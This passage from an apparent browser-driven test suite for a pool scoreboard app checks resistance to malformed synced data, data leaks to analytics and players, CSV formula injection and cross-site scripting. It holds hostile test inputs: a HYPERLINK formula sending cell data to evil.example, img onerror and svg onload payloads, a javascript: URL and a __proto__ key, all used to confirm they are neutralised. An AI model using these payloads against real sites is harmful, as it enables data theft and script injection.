      check("a part manifest pointing at parts that don't exist doesn't stop the sync: the note written after it still reaches Vic", !!got, { st, notes: await vic.evaluate((k) => localStorage.getItem(k), K.notes) });
      // a new device switching to the session: the broken value left out, everything else there
      const vic2 = await device("Vic-dos-2");
      await seed(vic2, {});
      await openApp(vic2, "");
      await login(vic2, "vic.player@example.com");
      const used = await useSpace(vic2, space, "player", "vic.player@example.com");
      check("...and a device switching to the session now still can (the broken value left out)", used === "ok", used);
      // a manifest that can't be right (too many parts, a bad generation)
      await writeDocs(MAL, space.id, { [K.archive]: { $pmcParts: { v: 1, gen: "x", count: 99999, length: -1 } } });
      const used2 = await useSpace(vic2, space, "player", "vic.player@example.com");
      check("...also with a manifest that can't be right (99,999 parts, a bad generation)", used2 === "ok", used2);
      if (used === "ok" || used2 === "ok") {
        await openApp(vic2, "");
        const notes2 = await vic2.evaluate((k) => localStorage.getItem(k), K.notes);
        check("...its data there (the note)", /after the broken manifest/.test(notes2 || ""), notes2);
      }
    }

    // ======================================================================== a value that breaks the app's start
    if (phase("brick")) {
      const space = await newSpace(MAL, "Brick night");
      const good = boardState([{ id: "ann", name: "Ann" }, { id: "bob", name: "Bob" }], [game(30, "Ann", "Bob")], { ann: 1 });
      await writeDocs(MAL, space.id, { [K.state]: good, [K.notes]: JSON.stringify({ "2026-11-01": "hello" }) });
      await addMember(MAL, space.id, VIC, "player");
      const vic = await device("Vic-brick");
      await seed(vic, {});
      await openApp(vic, "");
      await login(vic, "vic.player@example.com");
      check("Vic switches to the session", (await useSpace(vic, space, "player", "vic.player@example.com")) === "ok");
      await openApp(vic, "");
      await until(async () => (await cloud(vic)).phase === "synced", 20000, 300);
      // shapes that pass the checks of the first version but stop the app's start: each is left out now
      const bricks = {
        "a game's winnerIds an object": { [K.state]: boardState([{ id: "ann", name: "Ann" }, { id: "bob", name: "Bob" }], [game(5, "Ann", "Bob", { winnerIds: {} })], { ann: 2 }) },
        "a rating history with a null in it": { [K.ratings]: JSON.stringify({ Ann: { rating: 410, history: [null] } }) },
        "a contact that is null": { [K.contacts]: JSON.stringify({ Ann: null }) },
        "a saved rotation whose order is text": { "poolMasterCounter.rotations.v1": JSON.stringify([{ id: "r", name: "R", order: "x" }]) },
        "a player log day that is null": { [K.stats]: { Ann: { name: "Ann", sessions: [null] } } },
        "a player log day whose games are text": { [K.stats]: { Ann: { name: "Ann", sessions: [{ date: "2026-12-01", games: "x" }] } } },
        "a league without its members (opened at #league)": { [K.leagues]: JSON.stringify([{ id: "lg", name: "No members", teams: [{ id: "t", name: "T", members: "x" }] }]) }
      };
      for (const label of Object.keys(bricks)) {
        await writeDocs(MAL, space.id, bricks[label]);
        await vic.evaluate(() => window.PMCCloud.syncNow());
        await sleep(2500);
        let up = true;
        await vic.goto("about:blank");
        await vic.goto(ORIGIN + "/index.html" + (/#league/.test(label) ? "#league" : ""), { waitUntil: "networkidle2" });
        try { await booted(vic, 12000); } catch (e) { up = false; }
        check("the app still starts after Mal writes " + label, up, errors.slice(-2));
        // (put right again for the next one)
        await writeDocs(MAL, space.id, { [K.state]: good, [K.ratings]: "{}", [K.contacts]: "{}", "poolMasterCounter.rotations.v1": "[]", [K.stats]: {}, [K.leagues]: "[]" });
        if (!up) {
          // a bricked device can't take the fix in by itself: back as it was for the next case
          await seed(vic, {});
          await openApp(vic, "");
          await login(vic, "vic.player@example.com");
          await useSpace(vic, space, "player", "vic.player@example.com");
        }
        await openApp(vic, "");
        await until(async () => (await cloud(vic)).phase === "synced", 20000, 300);
      }
      errors.length = 0; // (the bricks' own errors, if any, were checked above)

      // a shape nothing checks deeply (a tournament with nothing in it) that breaks a page opened at start: the way out
      const T_KEY = "poolMasterCounter.tournament.v1";
      await writeDocs(MAL, space.id, { [T_KEY]: "{}" });
      await vic.evaluate(() => window.PMCCloud.syncNow());
      await until(() => vic.evaluate((k) => localStorage.getItem(k) === "{}", T_KEY), 20000, 400);
      await vic.goto("about:blank");
      await vic.goto(ORIGIN + "/index.html#tournament", { waitUntil: "networkidle2" });
      const rescue = await until(() => vic.evaluate(() => { const r = document.getElementById("cloud-rescue"); return r && !r.hidden && r.getClientRects().length > 0 && r.innerText; }), 25000, 400);
      check("a page that breaks at start on the session's data (#tournament, an empty tournament): a way out is offered - try again, back to this device", !!rescue && /stopped the app/.test(rescue) && !!(await vic.evaluate(() => document.getElementById("btn-cloud-rescue-local"))), rescue);
      // Mal puts it right: the device takes the fix in by itself and opens normally
      await writeDocs(MAL, space.id, { [T_KEY]: undefined });
      const healed = await until(async () => {
        try { return await vic.evaluate(() => { const l = document.getElementById("cloud-where-local"); return !!(l && l.__wired) && !document.getElementById("cloud-rescue"); }); } catch (e) { return false; }
      }, 40000, 500);
      check("...Mal puts the data right: the device takes the fix in by itself and opens normally again", !!healed);
      // 🔄 Try again: the board (not the page that broke) - the app opens
      await writeDocs(MAL, space.id, { [T_KEY]: "{}" });
      await until(() => vic.evaluate((k) => localStorage.getItem(k) === "{}", T_KEY).catch(() => false), 30000, 400);
      await vic.goto("about:blank");
      await vic.goto(ORIGIN + "/index.html#tournament", { waitUntil: "networkidle2" });
      await until(() => vic.evaluate(() => !!document.getElementById("btn-cloud-rescue-retry")), 25000, 400);
      await Promise.all([vic.waitForNavigation({ waitUntil: "networkidle2", timeout: 15000 }).catch(() => {}), vic.evaluate(() => document.getElementById("btn-cloud-rescue-retry").click())]);
      let boardUp = true;
      try { await booted(vic, 15000); } catch (e) { boardUp = false; }
      const where = await vic.evaluate(() => location.hash);
      check("...🔄 Try again: the board, without the page that broke - the app opens, still on the session", boardUp && !/tournament/.test(where) && (await cloud(vic)).mode === "online", { boardUp, where });
      // broken again; this time Vic leaves the session's data
      await vic.goto("about:blank");
      await vic.goto(ORIGIN + "/index.html#tournament", { waitUntil: "networkidle2" });
      await until(() => vic.evaluate(() => !!document.getElementById("btn-cloud-rescue-local")), 25000, 400);
      await vic.evaluate(() => document.getElementById("btn-cloud-rescue-local").click());
      await sleep(400);
      const asked = await vic.evaluate(() => { const c = document.getElementById("cloud-rescue-confirm"); return c && !c.hidden && c.innerText; });
      await Promise.all([vic.waitForNavigation({ waitUntil: "networkidle2", timeout: 15000 }).catch(() => {}), vic.evaluate(() => document.getElementById("btn-cloud-rescue-yes").click())]);
      let upAgain = true;
      try { await booted(vic, 15000); } catch (e) { upAgain = false; }
      const after = upAgain ? await cloud(vic) : null;
      const left = upAgain ? await vic.evaluate((k, s) => [localStorage.getItem(k), localStorage.getItem(s)], T_KEY, K.state) : "n/a";
      check("...📱 Back to this device: asked first, then the session's data cleared from this device, the app opens, on this device", !!asked && /stays online/.test(asked) && upAgain && after.mode === "local" && left[0] === null && !/Ann/.test(left[1] || ""), { asked, after, left });
      errors.length = 0; // (the broken page's own errors were the point)
    }

    // ======================================================================== the race's win counted once
    if (phase("count")) {
      const space = await newSpace(MAL, "Count night");
      const players = [{ id: "luc", name: "Luc" }, { id: "bob", name: "Bob" }, { id: "kim", name: "Kim" }, { id: "ann", name: "Ann" }];
      await writeDocs(MAL, space.id, { [K.state]: boardState(players, [game(30, "Luc", "Bob")], { luc: 4, kim: 2 }) });
      const mal = await device("Mal-count");
      await seed(mal, {});
      await openApp(mal, "");
      await login(mal, "mal.owner@example.com");
      check("Mal's own device works from the session (its owner)", (await useSpace(mal, space, "owner", "mal.owner@example.com")) === "ok");
      await openApp(mal, "");
      await until(async () => { const s = await cloud(mal); return s.phase === "synced" && !s.pending; }, 20000, 300);
      const serverState = async () => JSON.parse((await serverDocs(MAL, space.id))[K.state].value);
      const s0 = await serverState();
      // the next write lands on the server, but its answer never comes back (the network drops)
      let lost = 0;
      mal.__hold = (r) => {
        if (lost === 0 && r.method() === "POST" && /\/docs\/write$/.test(r.url())) {
          lost = 1;
          MAL("POST", "/spaces/" + space.id + "/docs/write", JSON.parse(r.postData())).then((res) => { lost = res.status === 200 ? 2 : -res.status; r.abort("failed"); });
          return true;
        }
        return false;
      };
      const fixScore = async (pg, winner, loser) => {
        await pg.evaluate(() => { const q = document.getElementById("quick-settings-panel"); if (q.classList.contains("hidden")) document.getElementById("btn-quick-settings").click(); });
        await pg.click("#btn-board-menu");
        await sleep(250);
        await pg.evaluate(() => document.querySelector('#board-menu-list .board-menu-row[data-menu-key="menu.fixScore"]').click());
        await sleep(250);
        await pg.evaluate((w) => { const li = [...document.querySelectorAll("#fix-score-list .fix-score-row")].find((r) => r.querySelector(".fix-score-name").firstChild.textContent === w); li.querySelector(".fix-score-plus").click(); }, winner);
        await sleep(250);
        await pg.evaluate((l) => [...document.querySelectorAll("#tournament-chooser-overlay .tournament-chooser-btn")].find((b) => b.textContent === l).click(), loser);
        await sleep(250);
        await pg.click("#btn-fix-score-done");
        await sleep(200);
      };
      await fixScore(mal, "Luc", "Bob");
      await until(() => lost === 2 || lost < 0, 15000, 100);
      check("(the write landed; its answer was lost)", lost === 2, lost);
      mal.__hold = null;
      await fixScore(mal, "Kim", "Ann");
      await until(async () => { const s = await cloud(mal); return s.phase === "synced" && !s.pending; }, 30000, 300);
      await sleep(1500);
      const s1 = await serverState();
      // (by name: the app gives players ids of its own when it loads)
      const winsOf = (s, name) => s.playerWins[(s.players.find((p) => p.name === name) || {}).id] || 0;
      check("a win whose write landed but whose answer was lost, then another win: each counted once (Luc +1, Kim +1, 2 games)",
        winsOf(s1, "Luc") === winsOf(s0, "Luc") + 1 && winsOf(s1, "Kim") === winsOf(s0, "Kim") + 1 && s1.gameHistory.length === s0.gameHistory.length + 2 && s1.gamesPlayedCount === s0.gamesPlayedCount + 2,
        { before: s0.playerWins, after: s1.playerWins, games: [s0.gameHistory.length, s1.gameHistory.length], played: [s0.gamesPlayedCount, s1.gamesPlayedCount] });
      errors.length = 0; // (the dropped answer's own network error)
    }

    // ======================================================================== usage tracking hears no name, address or code
    if (phase("analytics")) {
      const vic = await device("Vic-analytics");
      await seed(vic, { "poolMasterCounter.analyticsId.v1": "G-TEST12345" });
      await openApp(vic, "#settings/online");
      await login(vic, "vic.player@example.com");
      await openApp(vic, "#settings/online");
      await vic.evaluate(() => document.getElementById("cloud-where-online").click());
      await until(() => vic.evaluate(() => !!document.getElementById("cloud-join-code")), 8000);
      const space = await newSpace(MAL, "Secret Tuesday Club");
      const code = (await MAL("GET", "/spaces/" + space.id)).body.space.inviteCode;
      await vic.type("#cloud-join-code", code);
      await vic.click("#btn-cloud-join");
      await sleep(1500);
      await vic.type("#cloud-new-name", "Vics Private Night");
      await vic.evaluate(() => { document.getElementById("cloud-new-name").dispatchEvent(new Event("change", { bubbles: true })); });
      const sent = JSON.stringify(await vic.evaluate(() => window.PMCAnalytics && window.PMCAnalytics.sent));
      const leaks = [code, code.replace(/-/g, ""), "vic.player", "Secret Tuesday", "Vics Private", space.id].filter((x) => sent.indexOf(x) !== -1);
      check("📊 usage tracking (on): nothing of the invite code, the email, a session's name or id in what it sends", sent.length > 20 && leaks.length === 0, { leaks, sample: sent.slice(0, 400) });
    }

    // ======================================================================== what a player reads (the owner decided, 2026-12-06:
    // contacts and camera samples - and the Recover Data copies - are managers-only documents)
    if (phase("privacy")) {
      const space = await newSpace(MAL, "Privacy night");
      await writeDocs(MAL, space.id, {
        [K.state]: boardState([{ id: "ann", name: "Ann" }], [], {}),
        [K.contacts]: JSON.stringify({ Ann: { email: "ann@example.com", phone: "+1 555 0100", notes: "pays cash" } }),
        [K.camera]: { ann: { displayName: "Ann", descriptors: [[0.12, 0.5, 0.33]], info: [{ kind: "shooting", bend: 31, t: Date.now() }] } },
        [K.snaps]: [{ id: "s1", type: "playerStats", ts: isoAgo(100), label: "Stats of a deleted player", data: { name: "Gone Gary", sessions: [{ date: "2026-11-01", wins: 3 }] } }]
      });
      await addMember(MAL, space.id, VIC, "player");
      const docs = await serverDocs(VIC, space.id);
      const seen = Object.keys(docs).filter((k) => !docs[k].deleted);
      const asked = await VIC("POST", "/spaces/" + space.id + "/docs/get", { keys: [K.contacts, K.camera, K.snaps] });
      const view = (await VIC("GET", "/spaces/" + space.id)).body.space;
      console.log("INFO a player of a session reads: " + seen.join(", "));
      check("a player gets none of the managers-only documents - contacts, camera samples, Recover Data copies - not listed, \"missing\" when asked for",
        seen.indexOf(K.state) !== -1 && ![K.contacts, K.camera, K.snaps].some((k) => seen.indexOf(k) !== -1) && !/ann@example\.com|pays cash|descriptors|Gone Gary/.test(JSON.stringify(docs)) &&
        asked.body.docs.length === 0 && asked.body.missing.length === 3, { seen, asked: asked.body });
      const mine = await serverDocs(MAL, space.id);
      check("...while the session's owner reads them", [K.contacts, K.camera, K.snaps].every((k) => mine[k] && !mine[k].deleted), Object.keys(mine));
      console.log("INFO ...nor the members, their emails, the requests or the invite code: " + JSON.stringify(Object.keys(view)));
      check("(a player's view of the session has no members, emails, requests, invitations or invite code)", !view.members && !view.requests && !view.invites && !view.inviteCode, Object.keys(view));
    }

    // ======================================================================== CSV: no formula from a name
    if (phase("csv")) {
      const vic = await device("Vic-csv");
      await seed(vic, { [K.state]: boardState([{ id: "a", name: "=HYPERLINK(\"http://evil.example/?\"&A1,\"Click\")" }, { id: "b", name: "+Bob" }, { id: "c", name: "@Cal" }, { id: "d", name: "-Dee" }], [game(10, "=HYPERLINK(\"http://evil.example/?\"&A1,\"Click\")", "+Bob")], {}) });
      await openApp(vic, "#settings/day-report");
      const csv = await vic.evaluate(() => {
        const orig = URL.createObjectURL;
        URL.createObjectURL = function (b) { if (b && /csv/.test(b.type)) b.text().then((t) => { window.__csv = t; }); return orig.apply(this, arguments); };
        const b = document.getElementById("btn-day-report-csv");
        if (b) b.click();
        return !!b;
      });
      const text = await until(() => vic.evaluate(() => window.__csv), 5000);
      const cells = (text || "").split(/\r?\n/).map((l) => l.split(",")).flat();
      const formulas = cells.filter((c) => /^"?[=+@-]/.test(c) && !/^"?-?\d/.test(c));
      check("📄 the day report as CSV: a name starting with = + - @ comes out as text, never a formula", csv && !!text && formulas.length === 0, { formulas, head: (text || "").slice(0, 300) });
    }

    // ======================================================================== ✉️ /manage: what other people typed
    // (2026-12-07) A manager's emailed link shows who asks and the player name they typed; ➕ the Club's contacts are
    // a manager's document. Both are someone else's text on the manager's page: drawn as text, nothing runs.
    if (phase("landing")) {
      const ODD = "o'neil+&x@example.com"; // (an address can carry quotes and ampersands - and its owner confirmed it)
      const REQ = await signUpConfirmed(ODD);
      const space = await newSpace(MAL, "<svg onload=window.__pwned=3>Club");
      const ASKED = "\"><img src=x onerror=window.__pwned=1>Rex";
      const sent = await REQ("POST", "/spaces/invite-requests", { managerEmail: "mal.owner@example.com", playerName: ASKED });
      let mail = null;
      for (let i = 0; i < 40 && !mail; i++) {
        mail = (await (await fetch(API + "/dev/outbox?to=" + encodeURIComponent("mal.owner@example.com"))).json()).messages.find((x) => x.kind === "invite-request");
        if (!mail) await sleep(100);
      }
      check("✉️ a request with a hostile player name from an address with ' and &: accepted (202), Mal emailed - the name not in the email", sent.status === 202 && !!mail && !mail.text.includes("onerror"), { sent, link: mail && mail.link });
      const ml = await device("Mal-landing");
      await ml.setCookie({ name: "pmc_session", value: MAL.cookie().replace(/^pmc_session=/, "").split(";")[0], url: ORIGIN });
      await ml.goto(mail.link, { waitUntil: "networkidle0" });
      await ml.waitForFunction(() => document.querySelector("#requestBody .asks"), { timeout: 8000 }).catch(() => {});
      const land = await ml.evaluate(() => ({ at: location.pathname + location.search, asks: (document.querySelector("#requestBody .asks") || {}).textContent, options: [...document.querySelectorAll("#requestSpace option")].map((o) => o.textContent), imgs: document.querySelectorAll("#requestBody img, #requestBody svg").length }));
      const lp = await pwned(ml);
      check("...on Mal's /manage landing: the requester's address and the hostile name as text, the hostile Club name as text in the picker - nothing ran, no element made from them, the code out of the address",
        land.at === "/manage" && land.asks === ODD + " asks to join as " + ASKED + "." && land.options.includes("<svg onload=window.__pwned=3>Club") && land.imgs === 0 && !lp.flag && !lp.marker && !lp.handlers, { land, lp });
      // ➕ the contacts list: hostile names and addresses that aren't addresses
      await writeDocs(MAL, space.id, { [K.contacts]: JSON.stringify({ "<img src=x onerror=window.__pwned=4>Cy": { email: "cy@example.com" }, "Ok Name": { email: "javascript:alert(1)//@x.y" }, "Quote\"Name": { email: "q\"<b>@example.com" }, "__proto__": { email: "proto@example.com" } }) });
      await ml.goto(ORIGIN + "/manage", { waitUntil: "networkidle0" });
      await ml.waitForFunction(() => document.querySelectorAll("#spaceList button.open-row").length > 0, { timeout: 8000 }).catch(() => {});
      await ml.evaluate(() => [...document.querySelectorAll("#spaceList button.open-row")].find((b) => b.querySelector(".row-title").textContent === "<svg onload=window.__pwned=3>Club").click());
      await ml.waitForFunction(() => !document.getElementById("spaceView").hidden && document.querySelector("[data-block=contacts]:not([hidden]) button"), { timeout: 8000 }).catch(() => {});
      await ml.evaluate(() => [...document.querySelectorAll("[data-block=contacts] button")].find((b) => /Show the contacts/.test(b.textContent)).click());
      await ml.waitForFunction(() => document.querySelectorAll("ul.contact-list li").length > 0, { timeout: 8000 }).catch(() => {});
      const listed = await ml.$$eval("ul.contact-list li", (lis) => lis.map((li) => li.textContent));
      const cp = await pwned(ml);
      // (2026-12-07: a contact with no usable address is still a player to add - by name, "name only")
      check("➕ the Club's contacts drawn as text: the hostile name listed as it is; an address that isn't one never shown (that contact: name only); __proto__ left out - nothing ran",
        listed.length === 3 && listed.some((t) => t.includes("<img src=x onerror=window.__pwned=4>Cy") && t.includes("cy@example.com")) && listed.some((t) => t.startsWith("Ok Name") && t.includes("name only")) && listed.some((t) => t.startsWith("Quote\"Name") && t.includes("name only")) &&
        !listed.some((t) => /javascript|<b>|proto/.test(t)) && !cp.flag && !cp.marker && !cp.handlers && (await ml.$$eval("ul.contact-list img", (x) => x.length)) === 0, { listed, cp });
    }

    check("no page errors", errors.length === 0, errors);
  } catch (e) {
    console.log("FAIL the probe stopped: " + (e && e.stack || e));
    console.log("page errors so far: " + JSON.stringify(errors).slice(0, 3000));
    fails++;
  } finally {
    for (const ctx of contexts) { try { await ctx.close(); } catch (e) {} }
    if (browser) await browser.close();
    await stopBackend();
    try { fs.rmSync(TMP, { recursive: true, force: true }); } catch (e) {}
  }
  console.log(fails ? fails + " FAILED" : "all passed");
  process.exit(fails ? 1 : 0);
})();
